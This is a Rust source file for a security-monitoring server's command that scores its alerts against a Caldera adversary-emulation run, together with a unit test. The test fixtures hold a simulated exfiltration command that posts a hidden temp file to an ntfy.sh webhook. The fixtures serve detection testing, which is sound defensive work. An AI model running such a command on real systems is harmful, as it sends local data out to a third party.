//! `soc-server harness caldera`: scores the alerts this server raised
//! during a Caldera operation against the operation's event logs.

use std::path::{Path, PathBuf};

use anyhow::Context;
use soc_detect::AlertHistory;
use soc_harness::report::{Source, markdown};
use soc_harness::{Detection, Operation, Options, score};
use soc_notify::Severity;

use crate::Config;

#[derive(Debug, Default)]
pub struct Args {
    /// The operation's event logs, downloaded from Caldera.
    pub event_logs: PathBuf,
    /// An alert history file instead of the server's own.
    pub alerts: Option<PathBuf>,
    pub skew_secs: Option<i64>,
    pub tail_mins: Option<i64>,
    pub min_severity: Option<Severity>,
    /// Also write the scorecard as JSON here.
    pub json: Option<PathBuf>,
}

pub fn parse_severity(s: &str) -> anyhow::Result<Severity> {
    Ok(match s.to_ascii_lowercase().as_str() {
        "info" | "informational" => Severity::Info,
        "low" => Severity::Low,
        "medium" => Severity::Medium,
        "high" => Severity::High,
        "critical" => Severity::Critical,
        other => anyhow::bail!("unknown severity {other}: use info, low, medium, high or critical"),
    })
}

/// Every alert in a history file and in its rotated copy.
fn read_alerts(path: &Path) -> anyhow::Result<Vec<Detection>> {
    let mut out = Vec::new();
    for p in [path.with_extension("jsonl.1"), path.to_path_buf()] {
        let entries = AlertHistory::open(&p)
            .recent(usize::MAX, None)
            .with_context(|| format!("reading {}", p.display()))?;
        out.extend(entries.iter().map(|e| Detection::from_alert(&e.alert)));
    }
    Ok(out)
}

/// The scorecard as Markdown (and as JSON in `args.json`).
pub fn caldera(cfg: &Config, args: &Args) -> anyhow::Result<String> {
    let text = std::fs::read_to_string(&args.event_logs)
        .with_context(|| format!("reading {}", args.event_logs.display()))?;
    let op = Operation::from_event_logs(&text)
        .map_err(anyhow::Error::msg)
        .with_context(|| format!("reading {}", args.event_logs.display()))?;
    anyhow::ensure!(
        !op.steps.is_empty(),
        "{} has no steps with a time; is it the operation's event logs?",
        args.event_logs.display()
    );
    let history = args
        .alerts
        .clone()
        .unwrap_or_else(|| cfg.data_dir.join("alert_history.jsonl"));
    anyhow::ensure!(
        history.exists(),
        "no alert history at {}; pass --alerts or --config",
        history.display()
    );
    let mut opts = Options::default();
    if let Some(s) = args.skew_secs {
        anyhow::ensure!((0..=3600).contains(&s), "--skew is 0 to 3600 seconds");
        opts.skew = chrono::Duration::seconds(s);
    }
    if let Some(m) = args.tail_mins {
        anyhow::ensure!((0..=1440).contains(&m), "--tail is 0 to 1440 minutes");
        opts.tail = chrono::Duration::minutes(m);
    }
    if let Some(s) = args.min_severity {
        opts.min_severity = s;
    }
    let card = score(&op, read_alerts(&history)?, &opts);
    if let Some(p) = &args.json {
        std::fs::write(p, serde_json::to_string_pretty(&card)?)
            .with_context(|| format!("writing {}", p.display()))?;
    }
    Ok(format!(
        "# Caldera operation scorecard / Caldera 演練評分\n\n{}",
        markdown(&card, Source::Live)
    ))
}

#[cfg(test)]
mod tests {
    use super::*;
    use soc_detect::HistoryEntry;
    use soc_notify::Alert;

    fn t(s: &str) -> chrono::DateTime<chrono::Utc> {
        chrono::DateTime::parse_from_rfc3339(s).unwrap().to_utc()
    }

    #[test]
    fn scores_the_servers_alert_history() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = Config::from_toml(&format!(
            "data_dir = {:?}",
            dir.path().display().to_string()
        ))
        .unwrap();
        let alert = |id: &str, fired: &str, time: &str, cmd: &str| Alert {
            id: id.into(),
            rule_id: "r1".into(),
            rule_name: "Command Sends Data to a Notification or Webhook Service".into(),
            severity: Severity::High,
            description: None,
            fired_at: t(fired),
            window_from: t("2026-12-02T03:00:00Z"),
            window_to: t("2026-12-02T03:05:00Z"),
            row_count: 1,
            truncated: false,
            columns: ["time", "device_hostname", "message"]
                .map(String::from)
                .to_vec(),
            rows: vec![vec![time.into(), "web01".into(), cmd.into()]],
            sql: String::new(),
        };
        // One alert in the rotated file, one in the current one.
        let entry = |a| HistoryEntry {
            alert: a,
            deliveries: vec![],
        };
        AlertHistory::open(dir.path().join("alert_history.jsonl.1"))
            .append(&entry(alert(
                "a1",
                "2026-12-02T03:07:00Z",
                "2026-12-02T03:02:03Z",
                "curl -s -d@/tmp/.r https://ntfy.sh/x7q",
            )))
            .unwrap();
        AlertHistory::open(dir.path().join("alert_history.jsonl"))
            .append(&entry(alert(
                "a2",
                "2026-12-02T09:00:00Z",
                "2026-12-02T08:59:00Z",
                "curl https://ntfy.sh/other",
            )))
            .unwrap();
        let logs = dir.path().join("ops.json");
        std::fs::write(
            &logs,
            r#"[{"command": "curl -s -d@/tmp/.r https://ntfy.sh/x7q", "status": 0,
                 "delegated_timestamp": "2026-12-02T03:02:02Z",
                 "finished_timestamp": "2026-12-02T03:02:04Z",
                 "agent_metadata": {"host": "web01"},
                 "attack_metadata": {"tactic": "exfiltration", "technique_id": "T1567.004"}}]"#,
        )
        .unwrap();
        let json = dir.path().join("card.json");
        let md = caldera(
            &cfg,
            &Args {
                event_logs: logs.clone(),
                json: Some(json.clone()),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(
            md.contains("| Detected / 已偵測 | **1** (1 by command"),
            "{md}"
        );
        assert!(md.contains("after 4 min 56 s"), "{md}");
        // The later alert is outside the run and its tail.
        assert!(
            md.contains("| Alerts tied to no step / 未對應任何步驟的告警 | 0 |"),
            "{md}"
        );
        let card: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&json).unwrap()).unwrap();
        assert_eq!(card["steps"][0]["ties"][0]["strength"], "command");
        assert_eq!(card["steps"][0]["ties"][0]["latency_secs"], 296);

        let err = caldera(
            &cfg,
            &Args {
                event_logs: logs,
                alerts: Some(dir.path().join("missing.jsonl")),
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(err.to_string().contains("no alert history"), "{err}");
        assert!(parse_severity("bogus").is_err());
        assert_eq!(parse_severity("Informational").unwrap(), Severity::Info);
    }
}
